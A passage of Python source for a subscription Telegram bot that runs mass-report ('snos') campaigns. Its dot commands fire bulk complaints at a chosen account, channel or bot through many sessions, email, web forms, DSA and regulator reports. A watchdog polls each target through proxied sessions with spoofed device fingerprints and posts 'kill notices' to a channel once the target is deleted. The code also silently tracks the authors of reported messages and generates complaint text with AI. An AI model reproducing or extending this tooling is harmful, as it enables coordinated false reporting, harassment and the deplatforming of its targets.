                       else f"tg://user?id={msg.from_user.id}")
            await _biz_owner_ping(
                bot, rec,
                f"Клиент просит человека: {who}{uname} "
                f"(id {msg.from_user.id})\n"
                f"Последнее сообщение: {(msg.text or '')[:300]}\n"
                f"Ответь ему сам." + no_reply,
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[[
                    _btn(text="Открыть чат", url=btn_url)]]))
            await biz_send(bot, conn_id, chat_id,
                           "Передал владельцу, ответит как сможет.")
        return
    # ordinary client message: away auto-reply, once per gap, paused by /human
    st = _biz_chat(conn_id, chat_id)
    now = time.time()
    if not rec.get("away"):
        return
    if float(st.get("human_until") or 0) > now:
        return
    if now - float(st.get("last_auto") or 0) < BIZ_AUTO_GAP:
        return
    if await biz_send(bot, conn_id, chat_id,
                      rec.get("away_text") or BIZ_AWAY_DEFAULT):
        _biz_chat_set(conn_id, chat_id, last_auto=int(now))


@router.business_message()
async def biz_message(msg: Message, bot: Bot):
    conn_id = msg.business_connection_id or ""
    rec = await _biz_ensure(bot, conn_id)
    if not rec or not rec.get("enabled") or not msg.from_user:
        return
    cmd = _biz_parse(msg.text or "")
    log.info("business message conn=%s chat=%s from=%s cmd=%s",
             conn_id, msg.chat.id, msg.from_user.id,
             cmd[0] if cmd else "-")
    if int(rec.get("owner") or 0) == msg.from_user.id:
        await _biz_owner_command(msg, bot, conn_id, rec)
    else:
        await _biz_client_message(msg, bot, conn_id, rec)


@router.message(Command("biz"))
async def cmd_biz(msg: Message):
    """Admin view of business connections: /biz in the bot DM."""
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    conns = _biz_load().get("connections") or {}
    lines = []
    for cid, c in conns.items():
        lines.append(
            f"{cid[:12]}… owner={c.get('owner')} @{c.get('username') or '-'} "
            f"{'on' if c.get('enabled') else 'off'} "
            f"reply={'yes' if c.get('can_reply') else 'no'} "
            f"away={'yes' if c.get('away') else 'no'}")
    await msg.answer("Бизнес-подключения:\n"
                     + ("\n".join(lines) if lines else "нет"))


# ── quick dot commands ──────────────────────────────────
# One line in, one line out: the status message is edited in place while the
# blast runs and the final line is just the count. No log file, no buttons.
QUICK_FRAMES = ("▰▱▱▱▱▱▱▱", "▰▰▱▱▱▱▱▱", "▰▰▰▱▱▱▱▱", "▰▰▰▰▱▱▱▱",
                "▰▰▰▰▰▱▱▱", "▰▰▰▰▰▰▱▱", "▰▰▰▰▰▰▰▱", "▰▰▰▰▰▰▰▰")
QUICK_STEP = 1.2
QUICK_CAP = 300
QUICK_TEXT = "Отправляю жалобу…"
QUICK_CMDS = {"snos", "mail", "web", "dsa", "account", "strike", "channel",
              "reg", "bot"}
QUICK_ALIAS = {"strike": "account"}
QUICK_CAPS = {"snos": 300, "mail": 1800, "web": 1500, "dsa": 110,
              "account": 130, "channel": 150, "reg": 300, "bot": 150}
QUICK_LABELS = {"mail": "Отправляю письма…"}
QUICK_AD_URL = "https://t.me/ArchV3Here"


def quick_ad_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[[
        _btn(text="📎 Перейти в бота",
                             url=QUICK_AD_URL, style="danger")]])
QUICK_HELP = ("Быстрые команды:\n"
              ".snos <цель> [причина] — авто\n"
              ".web <цель> [причина] · .mail <цель> [причина]\n"
              ".dsa <цель> [причина] · .channel <цель> [причина]\n"
              ".account <цель> [причина] · .bot <цель> [причина]\n"
              ".reg [код|all] <цель> [причина]\n"
              ".help\n"
              "В бизнес-чате цель можно не писать — возьмётся собеседник.\n"
              "Причины: spam, fraud, violence, porn, child, drugs, "
              "personal, fake, other")


def _quick_parse(text: str) -> tuple[str, str, str] | None:
    body = (text or "").strip()
    if not body.startswith("."):
        return None
    parts = body[1:].split(None, 1)
    cmd = parts[0].lower() if parts else ""
    rest = parts[1].strip() if len(parts) > 1 else ""
    reason = "spam"
    toks = rest.split()
    if len(toks) > 1 and toks[-1].lower() in REASONS:
        reason = toks[-1].lower()
        rest = " ".join(toks[:-1])
    return cmd, rest, reason


def _quick_usage(cmd: str) -> str:
    if cmd == "reg":
        return "Формат: .reg [код|all] <ссылка|@username> [причина]"
    return f"Формат: .{cmd} <ссылка|@username> [причина]"


def _quick_allowed(uid: int) -> bool:
    """Dot commands are a subscription feature; the boss is always on."""
    if user_is_admin(uid):
        return True
    subs = load_subs()
    return has_premium(subs, uid) or _has_base_sub(subs, uid)


async def _quick_blast(cmd: str, target_raw: str, entity, mid, reason: str,
                       comment: str, codes: list[str]) -> dict:
    r = reason_meta(reason)
    if cmd == "snos":
        return await fire_auto(entity, comment, reason, msg_id=mid)
    if cmd == "mail":
        return await mail_bulk_send(target_raw, reason)
    if cmd == "web":
        return await fire_web_reports(target_raw, r["l"], comment, reason)
    if cmd == "dsa":
        from dsa_http import dsa_report
        return await dsa_report(target_raw, reason, comment, mid)
    if cmd == "account":
        return await fire_account_strike(entity, PROFILE_REPORT_TEXT, reason)
    if cmd == "channel":
        return await fire_channel_reports(entity, reason, comment, mid)
    if cmd == "bot":
        return await fire_bot_reports(entity, reason, mid, comment)
    if cmd == "reg":
        outs = await asyncio.gather(
            *(fire_regulator(code, target_raw, reason, comment)
              for code in codes),
            return_exceptions=True)
        merged = {"ok": 0, "fail": 0, "total": 0, "details": []}
        for o in outs:
            if isinstance(o, Exception):
                merged["fail"] += 1
            else:
                merged["ok"] += int(o.get("ok") or 0)
                merged["fail"] += int(o.get("fail") or 0)
                merged["total"] += int(o.get("total") or 0)
                merged["details"].extend(o.get("details") or [])
        return merged
    return {"ok": 0, "fail": 0, "total": 0, "details": []}


async def _quick_run(cmd: str, target_raw: str, reason: str, edit,
                     default_target: str = "") -> None:
    """One blast behind one live status line. `edit(text)` updates the same
    message; the final line is deliberately short."""
    cmd = QUICK_ALIAS.get(cmd, cmd)
    if NO_SESSIONS and cmd in {"snos", "account", "channel", "bot"}:
        await edit("⛔ Сессии в этой сборке отключены.")
        return
    raw = (target_raw or default_target).strip()
    if not raw:
        await edit("❌ Нет цели. " + _quick_usage(cmd))
        return
    codes: list[str] = []
    if cmd == "reg":
        # .reg de <цель> | .reg all <цель> | .reg <цель> = все площадки
        toks = raw.split()
        first = toks[0].lower() if toks else ""
        if first == "all":
            codes = list(REG_ORDER)
            raw = " ".join(toks[1:]).strip()
        elif first in REGULATORS:
            codes = [first]
            raw = " ".join(toks[1:]).strip()
        else:
            codes = list(REG_ORDER)
        if not raw:
            await edit("❌ Нет цели. " + _quick_usage(cmd))
            return
    target = parse_target(raw)
    entity = target["entity"]
    if not entity:
        await edit("❌ Не понял цель. " + _quick_usage(cmd))
        return
    if isinstance(entity, str) and entity.isdigit():
        entity = int(entity)
    mid = target.get("msg_id")
    task = asyncio.create_task(
        _quick_blast(cmd, raw, entity, mid, reason,
                     pick_comment(reason, cmd), codes))
    cap = QUICK_CAPS.get(cmd, QUICK_CAP)
    label = QUICK_LABELS.get(cmd, QUICK_TEXT)
    started = asyncio.get_event_loop().time()
    i = 0
    while not task.done():
        if asyncio.get_event_loop().time() - started > cap:
            task.cancel()
            break
        await edit(f"{QUICK_FRAMES[i % len(QUICK_FRAMES)]}\n{label}")
        i += 1
        await asyncio.sleep(QUICK_STEP)
    try:
        res = await task
    except asyncio.CancelledError:
        res = {"ok": 0, "total": 0}
    except Exception as e:
        log.error("quick %s crashed: %s", cmd, e)
        res = {"ok": 0, "total": 0}
    ok = int(res.get("ok") or 0)
    total = int(res.get("total") or 0)
    await edit(f"✅ Отправлено: {ok}/{total}" if ok
               else f"❌ Отправлено: 0/{total or 1}", quick_ad_kb())


@router.message(StateFilter(None), F.text.regexp(r"^\.[A-Za-z]"))
async def quick_dot_dm(msg: Message):
    """Dot commands in the bot DM: .snos/.web/.mail/.dsa/.account/.channel/.reg."""
    if not msg.from_user:
        return
    parsed = _quick_parse(msg.text or "")
    if not parsed:
        return
    cmd, rest, reason = parsed
    if cmd == "help":
        await msg.answer(_cx(QUICK_HELP, html=False))
        return
    if cmd not in QUICK_CMDS:
        return
    if not _quick_allowed(msg.from_user.id):
        await msg.answer("⛔ Команды доступны только с подпиской.")
        return
    if not rest:
        await msg.answer(_cx(_quick_usage(cmd), html=False))
        return
    status = await msg.answer(
        f"{QUICK_FRAMES[0]}\n{QUICK_TEXT}",
        link_preview_options=LinkPreviewOptions(is_disabled=True))

    async def edit(text: str, markup=None) -> None:
        try:
            await status.edit_text(
                _cx(text), parse_mode=ParseMode.HTML,
                link_preview_options=LinkPreviewOptions(is_disabled=True),
                reply_markup=markup)
        except Exception:
            pass

    await _quick_run(cmd, rest, reason, edit)


def _biz_interlocutor(msg: Message) -> str:
    """The other party of a business private chat: the target when the owner
    writes just `.snos` without one."""
    uname = getattr(msg.chat, "username", None)
    if uname:
        return f"@{uname}"
    return str(getattr(msg.chat, "id", "") or "")


async def _biz_quick_command(msg: Message, bot: Bot, conn_id: str,
                             rec: dict) -> None:
    """Same dot commands, but in the owner's business chats: status is a
    business message edited in place, replies come from the account."""
    parsed = _quick_parse(msg.text or "")
    if not parsed:
        return
    cmd, rest, reason = parsed
    chat_id = msg.chat.id
    if cmd == "help":
        await biz_send(bot, conn_id, chat_id, QUICK_HELP)
        return
    if cmd not in QUICK_CMDS:
        return
    if not _quick_allowed(int(rec.get("owner") or 0)):
        await biz_send(bot, conn_id, chat_id,
                       "⛔ Команды доступны только с подпиской.")
        return
    if not _biz_conn(conn_id).get("can_reply"):
        return
    # edit the command message itself when Telegram lets a business bot
    # touch the account's own message; otherwise post one status message
    status_id = getattr(msg, "message_id", 0)
    shown = bool(status_id) and await biz_edit(
        bot, conn_id, chat_id, status_id, f"{QUICK_FRAMES[0]}\n{QUICK_TEXT}")
    if not shown:
        status = await biz_say(bot, conn_id, chat_id,
                               f"{QUICK_FRAMES[0]}\n{QUICK_TEXT}")
        if status is None:
            return
        status_id = status.message_id

    async def edit(text: str, markup=None) -> None:
        await biz_edit(bot, conn_id, chat_id, status_id, text,
                       reply_markup=markup)

    await _quick_run(cmd, rest, reason, edit,
                     default_target=_biz_interlocutor(msg))


# ── report flow ─────────────────────────────────────────
# ── watchdog: цели под наблюдением ──────────────────────
class WatchFSM(StatesGroup):
    enter = State()


WATCH_FILE = Path(__file__).parent / "watchdog.json"
WATCH_INTERVAL = 60         # чек раз в минуту
WATCH_START_DELAY = 20
WATCH_MAX_PER_USER = 200
WATCH_DEFAULT_DAYS = 3
WATCH_SESS_CAP = 12          # параллельные пробы
WATCH_ALIVE_PING = 3600     # «цель жива» не чаще раза в час на цель
WATCH_BAD_SESSION_TTL = 300 # сессия, давшая сбой, отдыхает 5 минут
WATCH_DEAD_TTL = 30 * 86400 # один и тот же снос не переотправляем 30 дней

# подтверждение смерти — из monitor.py
WATCH_CONFIRM_ATTEMPTS  = getattr(monitor, "CONFIRM_ATTEMPTS",  3)
WATCH_CONFIRM_DELAY     = getattr(monitor, "CONFIRM_DELAY",     3.0)
WATCH_STRIKES_TO_ALERT  = getattr(monitor, "STRIKES_TO_ALERT",  2)

_watch_sem = asyncio.Semaphore(WATCH_SESS_CAP)
_watch_bad: dict[str, float] = {}


def load_watch() -> dict:
    try:
        return json.loads(WATCH_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {"seq": 0, "items": []}


# ── kill notices ────────────────────────────────────────
# confirmed death of a watched target is posted to the public log channel
KILL_CHANNEL_ID = int(os.getenv("KILL_CHANNEL_ID") or "-1004458766049")
TARGET_STATS_FILE = Path(__file__).parent / "target_stats.json"
# last known type/id/username per target, filled by every successful probe
_WATCH_META: dict[str, dict] = {}


_RUNTIME_BOT_USERNAME = ""


async def _remember_bot_username(bot) -> None:
    """The bot that actually runs the pool (token-dependent), not the default."""
    global _RUNTIME_BOT_USERNAME
    try:
        me = await bot.me()
        name = (getattr(me, "username", "") or "").strip()
        if name:
            _RUNTIME_BOT_USERNAME = name
    except Exception:
        pass


def _target_key(raw) -> str:
    """One canonical key per target.

    A complaint is filed with whatever the user pasted - @name, t.me/name or
    a whole post link - while the watchdog keeps the bare entity. Without
    this the kill notice looked up a key nobody had ever written and read
    0/0 for targets that had been reported."""
    s = str(raw or "").strip()
    m = re.search(r"t\.me/c/(\d+)", s, re.I)
    if m:
        return "-100" + m.group(1)
    m = re.search(r"(?:t\.me|telegram\.me)/([A-Za-z][A-Za-z0-9_]{3,31})"
                  r"(?:/\d+)?/?$", s, re.I)
    if m:
        return m.group(1).lower()
    return s.lstrip("@").lower()


def _watch_username(raw) -> str:
    """Public username of a target; '' for numeric ids and private links."""
    s = str(raw or "").strip()
    m = re.search(r"(?:t\.me|telegram\.me)/([A-Za-z][A-Za-z0-9_]{3,31})/?$", s)
    if m:
        return m.group(1)
    s = s.lstrip("@")
    return s if re.fullmatch(r"[A-Za-z][A-Za-z0-9_]{3,31}", s) else ""


async def _resolve_watch_entity(client, entity):
    """Resolve a watch target through the API, never the session cache.

    Telethon stores entities in the session file and hands them back without a
    network call, so a deleted bot kept looking alive. Usernames are resolved
    with contacts.ResolveUsernameRequest: USERNAME_NOT_OCCUPIED is the only
    hard death signal a username can give.

    Returns (entity, status, reason): status "" = resolved, "dead" = gone,
    "error" = needs a member session (numeric t.me/c id without access hash).
    """
    uname = _watch_username(entity)
    if not uname:
        try:
            return await client.get_entity(entity), "", ""
        except ValueError:
            return None, "error", ("\u0446\u0435\u043b\u044c "
                                   "\u043d\u0435 "
                                   "\u0440\u0435\u0437\u043e\u043b"
                                   "\u0432\u0438\u0442\u0441\u044f "
                                   "(\u043d\u0443\u0436\u0435\u043d "
                                   "@username \u0438\u043b\u0438 "
                                   "\u0441\u0435\u0441\u0441\u0438"
                                   "\u044f-\u0443\u0447\u0430\u0441"
                                   "\u0442\u043d\u0438\u043a)")
    from telethon.tl.functions.contacts import ResolveUsernameRequest
    from telethon.tl.types import PeerUser, PeerChannel, UserEmpty, ChatEmpty
    try:
        res = await client(ResolveUsernameRequest(uname))
    except Exception as e:
        if type(e).__name__ in ("UsernameNotOccupiedError",
                                "UsernameInvalidError"):
            return None, "dead", "username \u043d\u0435 \u0441\u0443\u0449\u0435\u0441\u0442\u0432\u0443\u0435\u0442"
        raise
    peer = getattr(res, "peer", None)
    ent = None
    if isinstance(peer, PeerUser):
        ent = next((u for u in res.users if u.id == peer.user_id), None)
    elif isinstance(peer, PeerChannel):
        ent = next((c for c in res.chats if c.id == peer.channel_id), None)
    if ent is None or isinstance(ent, (UserEmpty, ChatEmpty)):
        return None, "dead", "username \u043d\u0435 \u0441\u0443\u0449\u0435\u0441\u0442\u0432\u0443\u0435\u0442"
    return ent, "", ""


def _watch_meta_put(raw, **kw) -> None:
    key = _target_key(raw)
    if not key:
        return
    rec = _WATCH_META.get(key) or {}
    rec.update({k: v for k, v in kw.items() if v is not None})
    _WATCH_META[key] = rec


def _watch_meta_entity(raw, ent) -> None:
    from telethon.tl.types import User as _U
    try:
        if isinstance(ent, _U):
            _watch_meta_put(raw, type="bot" if ent.bot else "account",
                            id=ent.id, username=ent.username,
                            title=getattr(ent, "first_name", None))
        else:
            typ = ("channel" if getattr(ent, "broadcast", False)
                   else "group")
            _watch_meta_put(raw, type=typ, id=getattr(ent, "id", None),
                            username=getattr(ent, "username", None),
                            title=getattr(ent, "title", None))
    except Exception:
        pass


def _watch_meta_invite(raw, inv) -> None:
    chat = getattr(inv, "chat", None)
    if chat is not None:
        _watch_meta_entity(raw, chat)
        return
    typ = ("channel" if getattr(inv, "broadcast", False) else "group")
    _watch_meta_put(raw, type=typ, title=getattr(inv, "title", None))


def _target_stat_add(raw, ok: int = 0, fail: int = 0) -> None:
    """Accumulate sent/failed complaints per target for the kill notice."""
    key = _target_key(raw)
    if not key:
        return
    data = {}
    try:
        if TARGET_STATS_FILE.exists():
            data = json.loads(TARGET_STATS_FILE.read_text(encoding="utf-8"))
    except Exception:
        data = {}
    rec = data.get(key) or {}
    rec["ok"] = int(rec.get("ok") or 0) + max(0, int(ok or 0))
    rec["fail"] = int(rec.get("fail") or 0) + max(0, int(fail or 0))
    rec["last"] = int(time.time())
    data[key] = rec
    txt = json.dumps(data, ensure_ascii=False, indent=1)
    try:
        _atomic_write_text(TARGET_STATS_FILE, txt)
        # no throttle: a deploy restarts the runner and the working copy is
        # replaced by the repo version, so a counter that waited 180 s for
        # its commit was simply gone when the kill notice read it
        commit_file_to_repo("target_stats.json", "target stats", cooldown=0)
    except Exception:
        pass


def _target_stat_get(*raws) -> tuple[int, int]:
    """Sent/failed counters for a target under any key it was filed with."""
    try:
        data = json.loads(TARGET_STATS_FILE.read_text(encoding="utf-8"))
    except Exception:
        return 0, 0
    best = (0, 0)
    for raw in raws:
        rec = data.get(_target_key(raw)) or {}
        ok_n = int(rec.get("ok") or 0)
        fail_n = int(rec.get("fail") or 0)
        if ok_n + fail_n > best[0] + best[1]:
            best = (ok_n, fail_n)
    return best


def _watch_key(it: dict) -> str:
    return (f"{it.get('kind')}:{str(it.get('entity') or '').lower()}:"
            f"{it.get('msg_id') or ''}")


def save_watch(d: dict, force: bool = False) -> None:
    txt = json.dumps(d, ensure_ascii=False, indent=1)
    _atomic_write_text(WATCH_FILE, txt)
    commit_file_to_repo("watchdog.json", "watchdog update",
                        cooldown=0 if force else 90)
    try:
        store.push_async("watchdog", txt, force=force)
    except Exception:
        pass
    # The git commit above loses the race with other writers (sessions, db
    # snapshots) and a restart then resurrects already-reported deaths.
    # Contents API writes do not rebase — schedule one as the durable path.
    try:
        asyncio.create_task(store._gh_put_text("watchdog.json", txt,
                                               "watchdog update"))
    except Exception:
        pass


def _watch_add(uid: int, raw: str) -> tuple[dict | None, str]:
    d = load_watch()
    mine = [it for it in d["items"] if it["uid"] == uid]
    if len(mine) >= WATCH_MAX_PER_USER:
        return None, f"лимит: {WATCH_MAX_PER_USER} целей на юзера"
    tgt = (raw or "").strip()
    if not tgt:
        return None, "пусто"
    low = tgt.lower()
    if low.startswith(("http://", "https://")) and "t.me" not in low:
        kind, entity, msg_id = "url", tgt, None
    elif "t.me/+" in tgt or "joinchat/" in tgt:
        h = (tgt.split("+")[-1].split("/")[-1].split("?")[0]
             if "t.me/+" in tgt
             else tgt.split("joinchat/")[-1].split("?")[0])
        kind, entity, msg_id = "invite", h, None
    else:
        t = parse_target(tgt)
        if not t["entity"]:
            return None, "не разобрал цель"
        kind, entity, msg_id = "entity", t["entity"], t.get("msg_id")
    for it in d["items"]:
        if it["uid"] == uid and it["entity"] == entity and it["kind"] == kind:
            return it, "уже под наблюдением"
    d["seq"] = d.get("seq", 0) + 1
    item = {"id": d["seq"], "uid": uid, "kind": kind, "entity": entity,
            "msg_id": msg_id, "raw": tgt, "status": "alive",
            "until": time.time() + WATCH_DEFAULT_DAYS * 86400}
    d["items"].append(item)
    # a death already announced stays announced: re-adding the same target
    # must never re-post the notice into the channel (30-day TTL lifts it)
    save_watch(d, force=True)
    return item, "ok"


def _watch_remove_one(uid: int, raw: str) -> int:
    d = load_watch()
    keep = [it for it in d["items"]
            if not (it.get("uid") == uid
                    and str(it.get("raw") or "") == str(raw or ""))]
    removed = len(d["items"]) - len(keep)
    if removed:
        d["items"] = keep
        save_watch(d, force=True)
    return removed


def _watch_remove_all(uid: int) -> int:
    d = load_watch()
    keep = [it for it in d["items"] if it["uid"] != uid]
    removed = len(d["items"]) - len(keep)
    if removed:
        d["items"] = keep
        save_watch(d, force=True)
    return removed


def _watch_add_sender(uid: int, sender: str, origin: str = "") -> bool:
    """Silently track the complained message's author. No user-facing entry."""
    t = parse_target(sender)
    d = load_watch()
    for it in d["items"]:
        if (it.get("uid") == uid and it.get("admin_only")
                and str(it.get("entity")).lstrip("@").lower()
                == str(t["entity"]).lstrip("@").lower()):
            return False
    d["seq"] = d.get("seq", 0) + 1
    d["items"].append({
        "id": d["seq"], "uid": uid, "kind": "entity",
        "entity": t["entity"], "msg_id": None, "raw": sender,
        "origin": origin, "status": "alive", "admin_only": True,
        "until": time.time() + WATCH_DEFAULT_DAYS * 86400})
    d.setdefault("dead", {}).pop(_watch_key(d["items"][-1]), None)
    save_watch(d, force=True)
    return True


async def resolve_message_sender(entity, msg_id: int | None) -> str | None:
    """Resolve the author of a complained message via a pool session."""
    from telethon.tl.types import Channel as _SenderChannel, User as _SenderUser
    if not msg_id:
        return None
    sessions = [s for s in load_sessions() if not s.stem.startswith(".")]
    if not sessions:
        return None
    for sess in random.sample(sessions, min(4, len(sessions))):
        client = None
        try:
            fp = session_fingerprint(sess.stem)
            px = pin_for_session(sess.stem, load_pin_proxies())
            client = TelegramClient(
                str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                proxy=px, device_model=fp["device"],
                system_version=fp["system_version"],
                app_version=fp["app_version"], lang_code=fp["lang_code"])
            await asyncio.wait_for(client.connect(), timeout=10)
            m = await asyncio.wait_for(
                client.get_messages(entity, ids=msg_id), timeout=15)
            if not m or m.sender_id is None:
                continue
            sender = await asyncio.wait_for(
                client.get_entity(m.sender_id), timeout=15)
            if isinstance(sender, (_SenderUser, _SenderChannel)):
                return (f"@{sender.username}" if getattr(sender, "username", None)
                        else str(sender.id))
        except Exception as e:
            log.warning("sender resolve via %s failed: %s", sess.stem, e)
        finally:
            if client is not None:
                try:
                    await client.disconnect()
                except Exception:
                    pass
    return None


async def fetch_message_body(entity, msg_id: int | None) -> str:
    """Text/caption of the complained message — feeds the AI complaint texts."""
    if not msg_id:
        return ""
    led = _ledger_load()
    sessions = [s for s in load_sessions()
                if not s.stem.startswith(".") and session_usable(s.stem, led)[0]]
    for sess in random.sample(sessions, min(3, len(sessions))):
        client = None
        try:
            fp = session_fingerprint(sess.stem)
            px = pin_for_session(sess.stem, load_pin_proxies())
            client = TelegramClient(
                str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                proxy=px, device_model=fp["device"],
                system_version=fp["system_version"],
                app_version=fp["app_version"], lang_code=fp["lang_code"])
            await asyncio.wait_for(client.connect(), timeout=10)
            m = await asyncio.wait_for(
                client.get_messages(entity, ids=msg_id), timeout=15)
            if m:
                return (m.text or m.caption or "")[:600]
        except Exception as e:
            log.warning("message body via %s failed: %s", sess.stem, e)
        finally:
            if client is not None:
                try:
                    await client.disconnect()
                except Exception:
                    pass
    return ""


def _watch_list(uid: int) -> list[dict]:
    now = time.time()
    return [it for it in load_watch()["items"]
            if it["uid"] == uid and not it.get("admin_only")
            and it.get("until", 0) > now]


async def _watch_probe(kind: str, entity: str, msg_id: int | None,
                       sess: Path) -> tuple[str, str, bool]:
    """(status, reason, session_fault). status: alive|dead|msg_gone|error.
    session_fault=True — виновата сессия, а не цель: пробуем другую."""
    from telethon import errors as _wterr
    from telethon.tl.functions.messages import CheckChatInviteRequest
    from telethon.tl.types import User as _WUser
    fp = session_fingerprint(sess.stem)
    proxy = pin_for_session(sess.stem, load_pin_proxies())
    client = TelegramClient(
        str(sess.with_suffix("")), fp["api_id"], fp["api_hash"], proxy=proxy,
        device_model=fp["device"], system_version=fp["system_version"],
        app_version=fp["app_version"], lang_code=fp["lang_code"])
    try:
        await asyncio.wait_for(client.connect(), timeout=10)
        if not await client.is_user_authorized():
            return "error", "сессия не авторизована", True
        if kind == "invite":
            try:
                inv = await client(CheckChatInviteRequest(hash=entity))
                _watch_meta_invite(entity, inv)
                return "alive", "", False
            except (_wterr.InviteHashExpiredError, _wterr.InviteHashInvalidError):
                return "dead", "приглашение недействительно", False
            except _wterr.ChannelPrivateError:
                return "dead", "канал стал приватным или удалён", False
            return "error", "приглашение не проверено", False
        try:
            ent, rst, rreason = await _resolve_watch_entity(client, entity)
            if rst:
                return rst, rreason, False
            _watch_meta_entity(entity, ent)
        except (_wterr.UsernameNotOccupiedError, _wterr.UsernameInvalidError):
            return "dead", "username не существует", False
        except (_wterr.UserDeactivatedError, _wterr.UserDeactivatedBanError):
            return "dead", "аккаунт удалён или заблокирован", False
        except _wterr.ChannelPrivateError:
            return "dead", "канал/чат стал приватным или удалён", False
        except _wterr.RPCError as e:
            err = str(e).lower()
            if any(w in err for w in ("deactivated", "deleted", "banned")):
                return "dead", f"удалён или заблокирован: {e}", False
            return "error", f"RPC: {type(e).__name__}", False
        if isinstance(ent, _WUser) and (ent.deleted
                                        or getattr(ent, "deactivated", False)):
            return "dead", "аккаунт или бот удалён", False
        if getattr(ent, "deactivated", False):
            _rest, _rr = monitor.global_restriction(ent)
            return "dead", ("канал/чат удалён"
                             + (f" ({_rr})" if _rest else "")), False
        # restriction_reason ("law"/"porn"/geo) is a jurisdiction block, not
        # a deletion: the post above is still readable, so the target lives.
        # Only hard signals (username gone, ChannelPrivate/Banned, deleted)
        # count as death — everything else stays alive.
        if isinstance(ent, _WUser):
            # t.me/<user>/<id> — это личка, а не публичный пост: другая
            # сессия физически не видит чужой message_id. Живость самого
            # аккаунта уже проверена выше, поэтому None тут не удаление.
            return "alive", "", False
        if msg_id:
            try:
                m = await asyncio.wait_for(
                    client.get_messages(ent, ids=msg_id), timeout=15)
            except _wterr.RPCError as e:
                return "error", f"сообщение не прочитано: {type(e).__name__}", False
            if m is None:
                # Пустой ответ у сессии, которая не состоит в канале, —
                # это отсутствие доступа, а не удаление сообщения.
                try:
                    from telethon.tl.functions.channels import \
                        GetParticipantRequest
                    await client(GetParticipantRequest(channel=ent,
                                                       participant="me"))
                    member = True
                except Exception:
                    member = False
                if not member:
                    return "error", "нет доступа к каналу (сессия не участник)", True
                return "msg_gone", "сообщение удалено", False
            # a message can outlive its author: Telegram keeps the posts of a
            # deleted account in groups, so the message is not the target's
            # life signal on its own
            try:
                sid = getattr(m, "sender_id", None)
                if sid:
                    sender = await asyncio.wait_for(
                        client.get_entity(sid), timeout=15)
                    if isinstance(sender, _WUser) and (
                            sender.deleted
                            or getattr(sender, "deactivated", False)):
                        return "dead", "аккаунт отправителя удалён", False
            except Exception:
                pass
        return "alive", "", False
    except Exception as e:
        return "error", f"{type(e).__name__}: {e}", True
    finally:
        try:
            await client.disconnect()
        except Exception:
            pass


async def _watch_probe_url(url: str) -> str:
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(url, timeout=aiohttp.ClientTimeout(total=10),
                             headers={"User-Agent": "Mozilla/5.0"},
                             allow_redirects=True) as r:
                return "dead" if r.status in (404, 410) else "alive"
    except Exception:
        return "error"


def _watch_pool() -> list[Path]:
    """Живые сессии пула: мёртвые по статусу и недавно сбойные — мимо."""
    now = time.time()
    dead = {str(x) for x in (_status_load().get("dead") or [])}
    out = []
    for s in load_sessions():
        if s.stem.startswith(".") or s.stem in dead:
            continue
        if _watch_bad.get(s.stem, 0) > now:
            continue
        out.append(s)
    return out


async def _watch_check_one(it: dict, sessions: list[Path]) -> tuple[int, str, str]:
    """
    Проверяет одну цель.

    Плохой результат (dead/msg_gone/mismatch) подтверждается
    WATCH_CONFIRM_ATTEMPTS раз подряд с паузой WATCH_CONFIRM_DELAY.
    Только если все попытки дали одинаковый плохой статус — возвращаем bad.
    Это интеграция логики monitor.check_target_status в существующий пул сессий.
    """
    async with _watch_sem:
        if it["kind"] == "url":
            return it["id"], await _watch_probe_url(it["entity"]), ""
        if not sessions:
            return it["id"], "error", "нет живых сессий"

        BAD = {"dead", "msg_gone", "mismatch"}

        async def _one_probe() -> tuple[str, str]:
            """Одна проба — возвращает (status, reason) или ("error", ...)."""
            pool = list(sessions)
            random.shuffle(pool)
            for sess in pool[:6]:
                lock = _session_lock(sess)
                if lock.locked():
                    # a report blast holds its session for minutes; queueing
                    # behind it stalled whole sweeps for half an hour
                    continue
                try:
                    async with lock:
                        st, reason, fault = await asyncio.wait_for(
                            _watch_probe(it["kind"], it["entity"],
                                         it.get("msg_id"), sess), 30)
                except asyncio.TimeoutError:
                    _watch_bad[sess.stem] = time.time() + WATCH_BAD_SESSION_TTL
                    log.info("watchdog: %s timeout on %s — next session",
                             it.get("entity"), sess.stem)
                    continue
                if not fault:
                    if reason.startswith("цель не резолвится"):
                        it["_unres_until"] = time.time() + 3600
                    return st, reason
                _watch_bad[sess.stem] = time.time() + WATCH_BAD_SESSION_TTL
                log.info("watchdog: session %s fault (%s) — retry",
                         sess.stem, reason)
            return "error", "нет ответа от сессий"

        # ── первая проба ─────────────────────────────────────────────
        st, reason = await _one_probe()

        # хороший результат или ошибка сессии — возвращаем сразу
        if st not in BAD:
            return it["id"], st, reason

        # ── плохой результат — подтверждаем N-1 раз ─────────────────
        # monitor.check_target_status: нужно CONFIRM_ATTEMPTS последовательных
        # идентичных bad чтобы засчитать смерть
        confirmations: list[tuple[str, str]] = [(st, reason)]
        for _attempt in range(WATCH_CONFIRM_ATTEMPTS - 1):
            await asyncio.sleep(WATCH_CONFIRM_DELAY)
            cst, creason = await _one_probe()
            if cst == "error":
                # сессии не отвечают — не можем подтвердить
                log.info("watchdog: %s confirm attempt %d got error — abort",
                         it.get("entity"), _attempt + 2)
                return it["id"], "error", "нет сессий для подтверждения"
            confirmations.append((cst, creason))

        # все попытки одинаковы и bad — уверены в смерти
        unique_statuses = {s for s, _ in confirmations}
        if len(unique_statuses) == 1 and unique_statuses <= BAD:
            log.info("watchdog: %s CONFIRMED %s after %d checks",
                     it.get("entity"), st, len(confirmations))
            return it["id"], st, reason

        # нестабильный результат — не алертим, ждём следующего цикла
        log.info("watchdog: %s unstable %s — skip", it.get("entity"),
                 confirmations)
        return it["id"], "error", "нестабильный результат"


async def _watch_notify_alive(it: dict) -> None:
    if not _BOT:
        return
    plain = html_mod.escape(str(it.get("raw") or it["entity"]))
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        _btn(text="🔕 Отключить до сноса",
                             callback_data=f"watch:mute:{it['id']}")]])
    try:
        await _BOT.send_message(
            it["uid"],
            _cx(bq(f"<b>{NAME}</b>  —  👁 Сторож")
                + "\n\n🟢 <b>Цель жива</b>"
                + f"\n🎯 <code>{plain}</code>"
